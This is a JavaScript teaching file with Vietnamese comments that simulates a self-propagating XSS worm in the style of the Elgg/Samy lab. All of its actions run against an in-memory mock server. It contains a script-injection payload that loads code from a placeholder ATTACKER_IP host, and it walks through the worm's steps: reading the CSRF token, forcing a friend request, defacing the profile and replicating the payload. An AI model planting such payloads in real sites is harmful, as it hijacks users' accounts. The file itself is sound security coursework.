/*
 * ============================================================================
 *  w.js  —  MÔ HÌNH MÔ PHỎNG (SIMULATION ONLY) XSS Worm
 * ============================================================================
 *
 *  MỤC ĐÍCH GIÁO DỤC: minh họa LUỒNG hoạt động của một self-propagation
 *  XSS worm (link-based) cho bài tập An toàn máy tính.
 *
 *  ⚠️ AN TOÀN — ĐỌC KỸ:
 *   - File này KHÔNG gửi bất kỳ HTTP request nào tới ứng dụng thật.
 *   - KHÔNG đọc cookie, KHÔNG đăng nhập, KHÔNG sửa tài khoản thật.
 *   - KHÔNG phát tán payload sang hồ sơ của người dùng khác.
 *   - Toàn bộ thao tác diễn ra trên ĐỐI TƯỢNG DỮ LIỆU GIẢ LẬP (mockServer)
 *     nằm trong bộ nhớ, chỉ để quan sát và ghi log phục vụ quay video.
 *
 *  Chạy được ở 2 nơi:
 *   - Trình duyệt: mở trang bất kỳ, dán nội dung vào Console, gọi runDemo().
 *   - Node.js:     node webroot/w.js   (tự chạy runDemo()).
 *
 *  So với worm THẬT (phân tích trong docs/architecture.md): worm thật sẽ
 *  thay các lời gọi mock bên dưới bằng XMLHttpRequest/fetch tới endpoint của
 *  ứng dụng kèm CSRF token. Ở đây ta CỐ TÌNH không làm vậy.
 * ============================================================================
 */

(function () {
  "use strict";

  // Payload link-based mà worm thật sẽ ghi lại vào hồ sơ nạn nhân.
  // Ở đây chỉ dùng như DỮ LIỆU để minh họa, không được chèn vào app thật.
  var WORM_PAYLOAD = "<script src=http://ATTACKER_IP:8000/w.js></" + "script>";

  // Mã sinh viên dùng trong nội dung "About me" (theo đề bài).
  var MSV = "23001927"; // Nguyễn Đức Quang — thành viên nhóm

  // ------------------------------------------------------------------
  // 1) MÁY CHỦ GIẢ LẬP — thay cho ứng dụng web thật
  // ------------------------------------------------------------------
  var mockServer = {
    // "CSRF token" giả — chỉ để minh họa rằng worm thật cần token này.
    securityToken: { ts: 1700000000, token: "FAKE_TOKEN_mock_only" },

    // Cơ sở dữ liệu hồ sơ giả lập
    profiles: {
      samy: {
        name: "Samy (attacker)",
        about: "",
        brief: WORM_PAYLOAD,
        friends: [],
        infected: true,
      },
      alice: {
        name: "Alice (victim)",
        about: "Xin chào, tôi là Alice.",
        brief: "Sinh viên năm 3",
        friends: [],
        infected: false,
      },
      boby: {
        name: "Boby (victim)",
        about: "Tôi thích bóng đá.",
        brief: "Fan MU",
        friends: [],
        infected: false,
      },
    },

    getSecurityToken: function () {
      log("   [mock] Worm thật sẽ đọc CSRF token từ trang (vd elgg.security.token).");
      return this.securityToken;
    },

    // Mô phỏng endpoint kết bạn
    addFriend: function (viewer, targetId) {
      if (this.profiles[viewer].friends.indexOf(targetId) === -1) {
        this.profiles[viewer].friends.push(targetId);
      }
      log("   [mock] POST (giả) kết bạn: '" + viewer + "' -> '" + targetId + "'");
    },

    // Mô phỏng endpoint sửa profile
    editProfile: function (viewer, fields) {
      var p = this.profiles[viewer];
      if (fields.about !== undefined) p.about = fields.about;
      if (fields.brief !== undefined) p.brief = fields.brief;
      log("   [mock] POST (giả) sửa profile của '" + viewer + "'");
    },
  };

  // ------------------------------------------------------------------
  // 2) LOGGER — in ra cả Console trình duyệt lẫn Node
  // ------------------------------------------------------------------
  function log(msg) {
    if (typeof console !== "undefined" && console.log) console.log(msg);
  }
  function banner(title) {
    log("\n================ " + title + " ================");
  }

  // ------------------------------------------------------------------
  // 3) LOGIC WORM (phiên bản MÔ PHỎNG)
  //    Mô phỏng đúng 3 hành vi đề bài yêu cầu, trên 1 nạn nhân giả lập:
  //      (a) tự kết bạn với attacker
  //      (b) đổi About me = "Tài khoản này đã bị Hack bởi <MSV>"
  //      (c) ghi lại payload vào Brief Description (self-propagation)
  // ------------------------------------------------------------------
  function simulateWormOnVictim(victimId, attackerId) {
    banner("MÔ PHỎNG WORM TRÊN NẠN NHÂN: " + victimId);

    // Guard dữ liệu đầu vào: nếu hồ sơ giả lập không tồn tại thì dừng gọn,
    // không ném lỗi (tránh TypeError khi truy cập thuộc tính của undefined).
    if (!mockServer.profiles[victimId]) {
      log("[LỖI MÔ PHỎNG] Không có hồ sơ giả lập cho victim: '" + victimId + "'. Bỏ qua.");
      return;
    }
    if (!mockServer.profiles[attackerId]) {
      log("[LỖI MÔ PHỎNG] Không có hồ sơ giả lập cho attacker: '" + attackerId + "'. Bỏ qua.");
      return;
    }

    log("Bước 1: (worm thật) được tải qua <script src=...> khi nạn nhân xem profile.");
    mockServer.getSecurityToken();

    // Guard giống worm thật: không tự tấn công chính attacker.
    if (victimId === attackerId) {
      log("Bước 2: Bỏ qua — đang xem chính profile attacker (guard chống tự lặp).");
      return;
    }

    log("Bước 2: (a) Tự động kết bạn với attacker.");
    mockServer.addFriend(victimId, attackerId);

    log("Bước 3: (b) Đổi About me.");
    var aboutText = "Tài khoản này đã bị Hack bởi " + MSV;
    mockServer.editProfile(victimId, { about: aboutText });

    log("Bước 4: (c) Ghi lại payload vào Brief Description (self-propagation).");
    mockServer.editProfile(victimId, { brief: WORM_PAYLOAD });
    mockServer.profiles[victimId].infected = true;

    log("Kết quả mô phỏng hồ sơ '" + victimId + "':");
    log("   - friends : " + JSON.stringify(mockServer.profiles[victimId].friends));
    log("   - about   : " + mockServer.profiles[victimId].about);
    log("   - brief   : " + mockServer.profiles[victimId].brief);
    log(
      "   - infected: " + mockServer.profiles[victimId].infected + "  (chỉ cờ giả lập trong bộ nhớ)"
    );
  }

  // ------------------------------------------------------------------
  // 4) MINH HỌA KHÁI NIỆM LAN TRUYỀN — KHÔNG phát tán thật
  //    Chỉ giải thích bằng log rằng "nếu" Boby xem profile Alice đã nhiễm
  //    thì chuỗi sẽ lặp lại. KHÔNG tự động tác động lên hồ sơ khác.
  // ------------------------------------------------------------------
  function explainPropagation(fromVictim) {
    banner("GIẢI THÍCH LAN TRUYỀN (chỉ log, không thực thi)");
    log("Hồ sơ '" + fromVictim + "' hiện mang payload trong Brief Description.");
    log(
      "=> Trên app THẬT, bất kỳ ai xem '" + fromVictim + "' sẽ tải lại w.js và lặp lại chu trình."
    );
    log("=> Trong mô phỏng này, ta KHÔNG tự động làm điều đó để tránh phát tán.");
  }

  // ------------------------------------------------------------------
  // 5) DEMO
  // ------------------------------------------------------------------
  function runDemo() {
    banner("BẮT ĐẦU DEMO MÔ PHỎNG w.js (SIMULATION ONLY)");
    log(
      "Payload link-based minh họa: " +
        WORM_PAYLOAD +
        "  (độ dài " +
        WORM_PAYLOAD.length +
        " ký tự mẫu)"
    );
    simulateWormOnVictim("alice", "samy");
    explainPropagation("alice");
    banner("KẾT THÚC DEMO — không có request thật nào được gửi");
    return mockServer.profiles; // trả state giả lập để kiểm tra/log
  }

  // Xuất API để gọi thủ công trong Console trình duyệt
  if (typeof window !== "undefined") {
    window.wjsDemo = {
      runDemo: runDemo,
      simulateWormOnVictim: simulateWormOnVictim,
      mockServer: mockServer,
    };
    log("[w.js] Đã nạp mô hình mô phỏng. Gõ: wjsDemo.runDemo()");
  }

  // Tự chạy khi thực thi bằng Node.js
  if (typeof module !== "undefined" && typeof require !== "undefined" && require.main === module) {
    runDemo();
  }
})();
